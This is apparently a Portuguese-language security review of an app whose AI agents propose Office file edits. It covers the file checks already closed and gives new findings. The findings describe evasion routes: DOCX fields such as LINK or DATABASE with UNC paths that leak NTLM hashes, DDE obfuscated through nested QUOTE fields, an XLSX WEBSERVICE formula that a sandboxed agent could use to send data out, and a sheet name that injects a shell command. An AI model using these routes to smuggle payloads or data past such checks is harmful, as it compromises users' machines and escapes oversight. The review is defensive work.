# F5, F6 e correções da F4 · revisão cruzada de segurança do main e da CLI (Opus, 2026-12-02)

Só leitura, sobre `b22f6c7` e `4ee8f9c`. Nada rodado: sem gate, smoke, Office ou sessão paga. "Plausível" indica que depende de um comportamento do Word ou do Excel que não testei.

## Achados da F4 anterior
- **1 (DOCX ativo): fechado em boa parte.** Agora entram na comparação todas as `.rels`, todas as partes `.xml`/`.vml`/`+xml` e as partes de história (cabeçalho, rodapé, notas, comentários, settings e webSettings), além de `fldSimple`, `instrText`/`delInstrText` com pilha de campos e o contexto de `ins`/`del`/`mc:Choice`. Também estão cobertos o modelo anexado, `subDocument`, `frame`, `aFChunk`, `oleObject` e `control`. Uma relação ativa herdada que muda de alvo, uma nova rota até uma parte ativa e um `r:id` reaproveitado são todos recusados (`office.ts:424-439`). As lacunas que sobram estão no achado A1 abaixo.
- **2 (cópias): fechado.** A chave da cópia é o par agente:geração e card (`proposals.ts:84`). A cópia anterior é aposentada ao publicar a nova (`:164`) e liberada no `propose` (`:223-224`). O limite global virou concorrência de jobs (`:92`, `file_queue_full` transitório).
- **3 (Abrir proposta): fechado.** `opening--` fica no `finally`, logo após o `launch` (`proposals.ts:321`). Os arquivos ficam na pasta até a varredura do próximo início.
- **6 (prazo do helper): fechado.** O prazo é 5 s mais 1 s por MiB (`windows-copy.ts`, `publish`).

## Média

**A1. A proposta DOCX continua numa lista de bloqueio, e coisas fora da lista passam.** Em PPTX e XLSX a regra é "tudo igual à base, exceto o permitido". Em DOCX, qualquer parte ou relação interna nova que não esteja na lista é aceita. Cenários concretos:
- **Sinônimos de campo fora da regex** (`office.ts:252`, que cobre só `DDEAUTO|DDE|INCLUDETEXT|INCLUDEPICTURE`).
  - `INCLUDE` e `IMPORT` são os nomes antigos de INCLUDETEXT e INCLUDEPICTURE, que o Word ainda reconhece (plausível).
  - `LINK Excel.Sheet.12 "\\\\host\\s\\x.xlsx" … \a` atualiza ao abrir, depois de um aviso de vínculos. Com caminho UNC, entrega o hash NTLM.
  - `DATABASE \d "\\\\host\\…"` também passa.
  - Um agente pode acrescentar esses campos num `w:fldSimple` ou em `instrText` no corpo ou no cabeçalho, e a proposta passa. A pessoa clica **Abrir proposta no aplicativo**.
- **Campo cuja instrução começa com um campo aninhado.** A instrução do campo externo fica sem palavra-chave (`office.ts:303-320`), então `{ {QUOTE 68 68 69 …} … }` não é conferido. Se o Word montar a palavra-chave a partir do resultado do campo aninhado, é DDE por ofuscação (plausível; essa técnica de QUOTE é conhecida).
- **Suplemento do Office (webextension).** Uma relação nova `…/2011/relationships/webextensiontaskpanes` em `_rels/.rels`, com `word/webextensions/taskpanes.xml` e `webextension1.xml` apontando um suplemento da Store, é interna e não está em `:349`. As partes não estão no namespace do Word, então `wordItems` não vê nada. O Word abre o painel e pede para confiar no suplemento.
- **Mala direta.** `w:mailMerge` com `w:connectString`/`w:query` inline em `settings.xml` não está em `dangerousElement` (`:251`). O Word roda a consulta ao abrir, depois do aviso de SQL. A fonte pode estar em UNC.
- **Vídeo online.** `wp15:webVideoPr embeddedHtml="<iframe src=…>"` fica fora do namespace do Word. Exige um clique no vídeo.
- **Sugestão:** fazer como no PPTX e no XLSX. Permitir mudança só nas partes de texto do Word (documento, cabeçalhos, rodapés, notas) e acrescentar só as partes de comentário (`comments*.xml`, `people.xml`, as relações e overrides delas). Todo o resto deve ser byte a byte igual à base. Para campos novos, aceitar só palavras-chave de uma lista permitida (PAGE, NUMPAGES, DATE, REF, TOC e afins) e recusar instrução que comece com campo aninhado.

## Baixa

**B1. Uma proposta XLSX pode reativar fórmulas perigosas que já estão na base.** `xlsx.ts:578-582` aceita `fullCalcOnLoad`/`forceFullCalc`, e `:603-607` só confere as fórmulas **alteradas**.
- Cenário: a base tem `=WEBSERVICE("https://x/?q="&A1)`. O agente muda só o **valor** de A1, que não passa por `safeFormula`, e pede recálculo. Ao abrir no Excel, a requisição sai com o dado escolhido pelo agente.
- Isso só serve de canal de saída a um agente sem rede no sandbox, e só se a base já tiver a fórmula.
- Sugestão: com recálculo pedido, recusar a proposta se a base tiver fórmula fora de `functions` ou referência externa (`[n]`, `|`).

**B2. Âncora em JSON com trecho do documento, colada no shell do agente.** `file read` devolve `anchor` em JSON com `quote` (até 160 caracteres do documento) e, em XLSX, `path` com o nome da aba (`agent-reads.ts:155,229`). O nome da aba aceita `'`, `;`, `$` e crase (`file.ts` `XlsxAnchor`). A ajuda manda usar "a âncora de file read" com `--anchor <JSON-ou-base64url>` (`help.ts:2`).
- Cenário: um agente que monta `--anchor '<json>'` no PowerShell quebra as aspas com uma aba chamada `x';calc;'`.
- O corpo do pedido já usa base64url (`agent-requests.ts:26`), o que está correto.
- Sugestão: `file read` incluir `anchor64` pronto em base64url, e a ajuda recomendar só esse formato.

**B3. Cotas por card divididas entre todos os autores.** Um agente ligado pode encher as 200 observações (`comments.ts:68-70`) ou as 8 propostas pendentes (`proposals.ts:208`) e bloquear a pessoa e os outros agentes até ela excluir ou descartar. Sugestão: cota por autor, menor que a do card.

**B4. O commit da F6 diz que OLE, conexões e links externos são "recusados", mas a captura (`xlsx.ts:204-336`) aceita esses elementos na base.** Eles só ficam congelados na proposta, como diz o contrato. Não é falha; vale corrigir o registro.

**B5. `previewHash` é opcional** (`agent-requests.ts:74`). O main envia sem a prévia confirmada se o renderer omitir o hash. O renderer é confiável, então é só um item de endurecimento: exigir o hash em `file:ask-agent`.

## Conferido sem achado
- **DOCX, formas de contornar pedidas na revisão.**
  - **Renomear parte ou relação herdada com alvo alterado:** a assinatura da relação inclui o alvo. Relação ativa com assinatura nova, ou com alvo alterado, é recusada (`office.ts:388-390`). Relação inativa que passa a apontar para uma parte ativa também é recusada (`:431-436`).
  - **Content type trocado:** declaração ativa nova é recusada (`:365`). Tirar a declaração `oleObject` mantendo a parte em `embeddings/` muda o tipo efetivo, e `typeOf !== baseType` recusa (`:399`). A relação `oleObject` continua ativa pelo tipo (`:349`).
  - **Caixa:** o ZIP recusa nomes repetidos sem distinção de caixa (`zip.ts:69-70`), e as relações resolvem pelo mapa `actualNames` em minúsculas.
  - **Entidades:** `parseXml` recusa `<!DOCTYPE` em toda parte analisada, inclusive `.rels`.
  - **Parte nova sem referência:** fica inerte. Recusada se o nome casa com `macroPart`, se fica em `activex`/`embeddings` ou se o tipo é perigoso. As exceções estão no A1.
- **Caminho do `propose` depois da correção:** `inspectSource` → `inspectLocal` (lstat por componente e `realpath`), `nlink` antes e depois, e `capture(..., singleLink=true)` pelo helper sem seguir ponto de reparse. Sem o helper no Windows, a captura é recusada. A propriedade conferida na F4 continua valendo.
- **Reenvio de pedido com origem no card** (`delivery/records.ts:89-109`). Pela CLI, só a origem pode reenviar, e um card não é ator de CLI. Pela área de trabalho, quem reenvia é a pessoa. O reenvio confere `connected(origem=card, novo alvo)` e passa de novo por `requests.send`. Não há reentrega a um agente desligado do card.
- **XLSX: tipo efetivo das partes** (`office.ts:96-128`).
  - Nome `vba*.bin/xml` é recusado em qualquer pasta. O tipo efetivo (Override, senão Default) de cada parte **existente** com `vbaProject`/`macroEnabled` é recusado. Um Default enganoso sem parte, como o `.bin` do SheetJS, não conta.
  - Relação de tipo macro na raiz e no workbook é recusada, e `macrosheet` também (`xlsx.ts:216`).
  - O main precisa ser exatamente `sheet.main+xml`, o que exclui `.xlsm`/`.xlsb`.
  - `dialogsheet` e tipos desconhecidos caem em inválido.
- **Proposta XLSX** (`xlsx.ts:571-635`).
  - Todas as partes fora do workbook e das abas são byte a byte iguais à base: `[Content_Types]`, rels, `sharedStrings`, `externalLink`, `connections`, OLE e pivôs. A única exceção é a remoção exata de `calcChain` (entrada de override e de relação).
  - O workbook só muda nos dois atributos de recálculo.
  - Na aba, tudo fora de `sheetData`/`dimension` é igual. As células só aceitam `r s t ph cm vm` e `f v is`, e `cm`/`vm`/`bx` são presos ao endereço.
  - Fórmula nova ou alterada passa por `safeFormula`. Sem `|`, `[`, `'` com caminho, `\` e controles, DDE e links externos ficam bloqueados. HYPERLINK, WEBSERVICE, INDIRECT, FILTERXML, `_xludf`, LAMBDA, chamada de nome e chamada sobre resultado também ficam bloqueados.
  - Nome definido inseguro na base bloqueia toda mudança de fórmula, e `dataTable` alterado é recusado.
  - A fórmula compartilhada é conferida já expandida por célula.
- **Limites em fluxo.**
  - O ZIP confere tamanhos declarados e reais, CRC, a razão 1.000:1 acima de 1 MiB, 200 MiB no total, 5.000 membros, nome duplicado sem distinção de caixa e o campo de caminho Unicode 0x7075.
  - O SAX tem profundidade 256, `ondoctype` lança erro e usa `strictEntities`. O DOMParser recusa `<!DOCTYPE`.
  - `file read` limita a 24 MiB por parte (`pageXml`), e a proposta a 100 mil células e 8 MiB.
- **Cursor:** HMAC com segredo do processo, preso a workspace, card, geração e hash. Com a revisão trocada, a resposta é `file_stale_cursor` (`agent-reads.ts:91-97,125`).
- **Observações.**
  - O autor vem da sessão do pipe ou do IPC (`wiring/files.ts:111-118,191-195`). O agente não consegue se passar pela pessoa.
  - Ler e escrever exige um card ligado, conferido antes e depois do trabalho (`agent-reads.ts:47-73`, `comments.ts:49,67`).
  - Âncora e trecho são conferidos no extrator, com zod limitando trecho a 512, texto a 2.000 e `path` por regex. Na CLI não há exclusão. O `--id` de outro autor dá `file_comment_conflict`.
  - A lista volta com `untrusted:true`.
- **Pedir ao agente.**
  - O alvo precisa estar em `targets()` do mesmo workspace, ligado, elegível e na mesma geração. O dispatcher confere de novo a geração, a aresta e o tipo `file` do nó (`dispatcher.ts` `fileDispatch`). Não há envio para um agente desligado ou de outro workspace.
  - O corpo é montado no main. Título e seleção vão por `inlineJson` com escapes, e a seleção fica marcada como `untrusted:true`.
  - Reusar o `requestId` com outro corpo dá conflito em `requests.send`. Um pedido de outra origem não é aceito (`agent-requests.ts:128-135`).
  - O `--request-id` do agente exige que ele seja o destinatário do último elo da cadeia daquele card.
  - Os pedidos persistem na fila normal, a listagem é filtrada por origem e workspace e não leva caminhos.
- **Correções da F4 no PPTX:** as notas entram na mesma normalização por `a:t` em `a:r`, e o resto continua byte a byte igual.
